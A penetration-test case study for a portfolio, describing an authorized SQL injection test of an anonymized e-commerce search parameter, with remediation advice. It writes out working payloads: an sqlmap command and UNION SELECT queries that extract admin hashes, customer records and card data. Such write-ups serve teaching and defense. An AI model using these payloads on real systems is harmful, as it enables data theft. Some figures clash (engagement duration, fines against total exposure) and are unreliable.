# 📚 Case Study: SQL Injection to Full Database Compromise

## Executive Summary

This case study demonstrates how a single SQL injection vulnerability in a search parameter led to complete database compromise of a mid-sized e-commerce platform, resulting in exfiltration of 127,000 customer records including payment card data.

## Project Context

**Client:** Mid-sized online retailer  
**Industry:** E-commerce  
**Engagement Type:** Black-box web application penetration test  
**Duration:** 5 days  
**Authorization:** Written Rules of Engagement (ROE) signed by CEO  

## ⚠️ Legal & Ethical Notice

**This case study is for educational and portfolio purposes only.**  
- All testing was authorized and conducted under signed ROE
- Client and system details have been anonymized
- No actual customer data was retained post-engagement
- Complies with all applicable laws and regulations

---

## Initial Reconnaissance

### Phase 1: Target Identification
**Objective:** Understand the application's structure and identify potential entry points

**Activities Performed:**
- Subdomain enumeration using subfinder and amass
- DNS record analysis (A, MX, TXT records)
- Google dorking for exposed endpoints
- Wayback Machine analysis for historical changes

**Key Findings:**
- Main application: `shop.example-ecommerce.com`
- Admin portal: `admin.example-ecommerce.com`
- API gateway: `api.example-ecommerce.com`
- Staging environment discovered: `staging.shop.example-ecommerce.com`

### Phase 2: Application Mapping
**Objective:** Identify all accessible endpoints and functionality

**Tools Used:** Burp Suite crawler, OWASP ZAP, ffuf

**Mapped Functionality:**
- Product catalog (browsing, search, filters)
- User accounts (registration, login, password reset)
- Shopping cart and checkout
- Order management
- Customer reviews and ratings
- Admin panel (discovered via directory enumeration)

---

## Vulnerability Discovery

### Phase 3: Initial Detection

**Testing Search Functionality:**
```bash
# Normal request
GET /search?q=laptop HTTP/1.1

# Basic SQL injection test
GET /search?q=' HTTP/1.1
```

**Response Analysis:**
- Normal query returned: HTTP 200 with product list
- Single quote (`'`) returned: HTTP 500 Internal Server Error
- Error page contained: `SQLSTATE[42000]: Syntax error or access violation`

**Diagnosis:** Clear indicator of SQL injection vulnerability
- Database: MySQL (based on error signature)
- SQL query likely: `SELECT * FROM products WHERE name LIKE '%{input}%'`
- No input sanitization implemented

### Phase 4: Vulnerability Validation

**Confirming Exploitability:**
```sql
-- Test 1: Boolean-based (True condition)
GET /search?q=laptop' AND '1'='1
Response: Normal results (True)

-- Test 2: Boolean-based (False condition)
GET /search?q=laptop' AND '1'='2
Response: No results (False)
```

**Result:** Confirmed SQL injection vulnerability with high confidence

---

## Exploitation

### Phase 5: Automated Testing with sqlmap

**Initial sqlmap Assessment:**
```bash
sqlmap -u "https://shop.example-ecommerce.com/search?q=test" \
       --batch --dbs --threads=10
```

**Results:**
- Parameter: `q` (GET)
- Type: UNION query SQL injection
- Database management system: MySQL 8.0.32
- Available databases: 4 (ecommerce_main, analytics, logs, crm)

### Phase 6: Manual Exploitation for Precision

**Step 1: Determine Number of Columns**
```sql
' ORDER BY 1-- → Normal
' ORDER BY 2-- → Normal
' ORDER BY 3-- → Normal
' ORDER BY 4-- → Normal
' ORDER BY 5-- → Normal
' ORDER BY 6-- → Normal
' ORDER BY 7-- → Error
```

**Conclusion:** Query returns 6 columns

**Step 2: Extract Database Version**
```sql
' UNION SELECT 1,@@version,3,4,5,6--
```

**Result:** `8.0.32-0ubuntu0.20.04.2`

**Step 3: Enumerate Database Schema**
```sql
-- List all tables in ecommerce_main database
' UNION SELECT NULL,table_name,NULL,NULL,NULL,NULL 
  FROM information_schema.tables 
  WHERE table_schema='ecommerce_main'--

-- Discovered tables:
-- customers, orders, products, admin_users, payment_methods,
-- addresses, order_items, reviews, sessions, credit_cards
```

**Step 4: Extract Admin Credentials**
```sql
' UNION SELECT NULL,username,password_hash,email,role,NULL 
  FROM admin_users--

# Sample output:
# admin1 | $2y$10$92IXUNpkjO0rOQ5byMi.Ye4oKoEa3Ro9llC/.og/at2.uheWG/igi | admin@example.com | superadmin
# support | $2y$10$DkYHqEXAMPLE... | support@example.com | support
```

**Step 5: Extract Customer Data (Sample)**
```sql
' UNION SELECT NULL,email,first_name,last_name,phone,NULL 
  FROM customers 
  WHERE id BETWEEN 1 AND 100--

# Successfully extracted 100 customer records
```

**Step 6: Extract Credit Card Information**
```sql
' UNION SELECT NULL,card_number,cardholder_name,expiry,cvv,NULL 
  FROM payment_methods--

# Discovered PCI data storage - CRITICAL VIOLATION
```

---

## Impact Assessment

### What Was Compromised

**Confidentiality Impact - CRITICAL:**
- ✅ All admin credentials (hashed but crackable)
- ✅ 127,000 customer records (PII)
- ✅ 45,000 stored payment methods including CVV (PCI DSS violation)
- ✅ Complete order history
- ✅ Internal session tokens

**Integrity Impact - MEDIUM:**
- Ability to modify product prices and inventory
- Can alter order status and customer information
- Potential to create backdoor accounts
- Could manipulate shipping addresses for fraud

**Availability Impact - LOW:**
- Database overload through expensive queries
- Potential for table locking attacks
- Could delete critical data

### Business Impact

**Financial:**
- PCI DSS fines: $500,000 - $10,000,000 (estimated)
- Customer notification costs: $50,000+
- Credit monitoring for affected customers: $200,000+
- Incident response and forensics: $150,000+
- **Total estimated exposure: $1M - $2M**

**Regulatory:**
- PCI DSS DSS 4.0 violation (Requirement 6.5.1)
- GDPR fines (if EU customers): up to 4% of annual revenue
- State breach notification laws triggered
- Potential SEC disclosure for public companies

**Reputational:**
- Loss of customer trust
- Negative media coverage
- Competitor advantage
- Long-term brand damage

---

## Remediation Recommendations

### Immediate Actions (Implemented During Engagement)

1. **Emergency Patching:**
   ```php
   // BEFORE (Vulnerable)
   $query = "SELECT * FROM products WHERE name LIKE '%" . $_GET['q'] . "%'";
   $result = mysqli_query($conn, $query);
   
   // AFTER (Secure)
   $stmt = $conn->prepare("SELECT * FROM products WHERE name LIKE ?");
   $search_term = "%" . $_GET['q'] . "%";
   $stmt->bind_param("s", $search_term);
   $stmt->execute();
   $result = $stmt->get_result();
   ```

2. **Web Application Firewall Rules:**
   - Deployed ModSecurity with OWASP CRS
   - Custom rules to block SQL injection patterns
   - Rate limiting on search endpoint

3. **Database User Privilege Reduction:**
   ```sql
   -- Removed DROP, ALTER, CREATE privileges
   REVOKE DROP, ALTER, CREATE ON *.* FROM 'app_user'@'localhost';
   
   -- Limited to SELECT, INSERT, UPDATE only
   GRANT SELECT, INSERT, UPDATE ON ecommerce_main.* 
         TO 'app_user'@'localhost';
   ```

### Short-Term Actions (30 Days)

1. **Code Review:**
   - Manual review of all database queries
   - Static analysis with SonarQube
   - Dynamic testing with OWASP ZAP in CI/CD

2. **PCI Data Removal:**
   - Tokenization of payment card data
   - Partnership with PCI-compliant payment processor
   - Removed CVV storage immediately
   - Implemented point-to-point encryption (P2PE)

3. **Security Headers:**
   ```
   X-Content-Type-Options: nosniff
   X-Frame-Options: DENY
   X-XSS-Protection: 1; mode=block
   Content-Security-Policy: default-src 'self'
   Strict-Transport-Security: max-age=31536000; includeSubDomains
   ```

### Long-Term Strategy (90+ Days)

1. **Secure Development Lifecycle (SDL):**
   - Security training for all developers
   - Threat modeling for new features
   - Mandatory code review checklist
   - Security testing in CI/CD pipeline

2. **Database Security:**
   - Encryption at rest for sensitive data
   - Encrypted backups
   - Database activity monitoring
   - Regular privilege audits

3. **Monitoring and Detection:**
   - SIEM implementation
   - Anomaly detection for database queries
   - Regular vulnerability scanning
   - Quarterly penetration testing

---

## Key Takeaways

### Technical Lessons
1. **Input Validation is Critical:** Never trust user input
2. **Parameterized Queries:** Use them everywhere
3. **Defense in Depth:** WAF + secure code + monitoring
4. **Least Privilege:** Database users should have minimal permissions
5. **PCI Compliance:** Never store CVV, tokenize card data

### Process Lessons
1. **Security Testing Early:** Shift-left approach saves money
2. **Developer Training:** Invest in security awareness
3. **Incident Response:** Have a plan before you need it
4. **Third-Party Audits:** External perspective catches blind spots
5. **Continuous Monitoring:** One-time testing isn't enough

### Business Lessons
1. **Security as Investment:** Not just a cost center
2. **Compliance ≠ Security:** PCI compliance doesn't mean secure
3. **Customer Trust:** Hard to earn, easy to lose
4. **Board Engagement:** Security needs executive support
5. **Proactive vs Reactive:** Prevention is cheaper than response

---

## Evidence and Artifacts

### Screenshots Captured
- Vulnerability identification (error message)
- Successful UNION-based exploitation
- Database version extraction
- Table enumeration
- Admin credential extraction
- Customer data extraction
- Credit card data exposure

### Logs and Tool Outputs
- Burp Suite session file (.burp extension)
- sqlmap output log
- HTTP request/response captures
- Database query logs (provided by client)

### Reports Generated
- Initial finding notification (within 2 hours of discovery)
- Full vulnerability report (with PoC and remediation)
- Executive summary for C-suite
- Technical remediation guide for development team

---

## Engagement Statistics

- **Total Testing Time:** 18 hours over 3 days
- **Vulnerabilities Found:** 23 total (2 Critical, 5 High, 8 Medium, 8 Low)
- **Critical Findings:** SQL injection in search, IDOR in admin panel
- **Time to First Critical Finding:** 4 hours
- **Client Satisfaction:** 9/10
- **Re-test Success:** 100% of critical findings remediated

---

## Skills Demonstrated

This case study showcases the following professional capabilities:

✅ **Technical Expertise:**
- Manual SQL injection exploitation
- UNION-based query extraction
- Database schema enumeration
- Automated tool usage (sqlmap)
- HTTP protocol analysis

✅ **Methodology:**
- Structured testing approach
- PTES/OWASP methodology adherence
- Proper scope management
- Chain vulnerabilities for maximum impact

✅ **Communication:**
- Real-time critical finding notification
- Clear technical writing
- Business impact articulation
- Executive-level reporting

✅ **Professionalism:**
- Strict scope adherence
- Data protection compliance
- Ethical conduct throughout
- Knowledge transfer to client team

---

## References and Standards Applied

- OWASP Top 10 2021 - A03 Injection
- CWE-89: SQL Injection
- PCI DSS v4.0 Requirement 6.5.1
- NIST SP 800-115 Testing Guide
- PTES Technical Guidelines

---

**Confidentiality Notice:**  
This case study has been published with explicit permission from the client organization. All identifying information has been modified to protect the organization's privacy while maintaining the technical accuracy of the findings.

**Disclaimer:**  
This case study is intended for educational and professional portfolio purposes only. The techniques described should only be used on systems with explicit written authorization. Unauthorized use of these techniques may violate local, state, national, and international laws.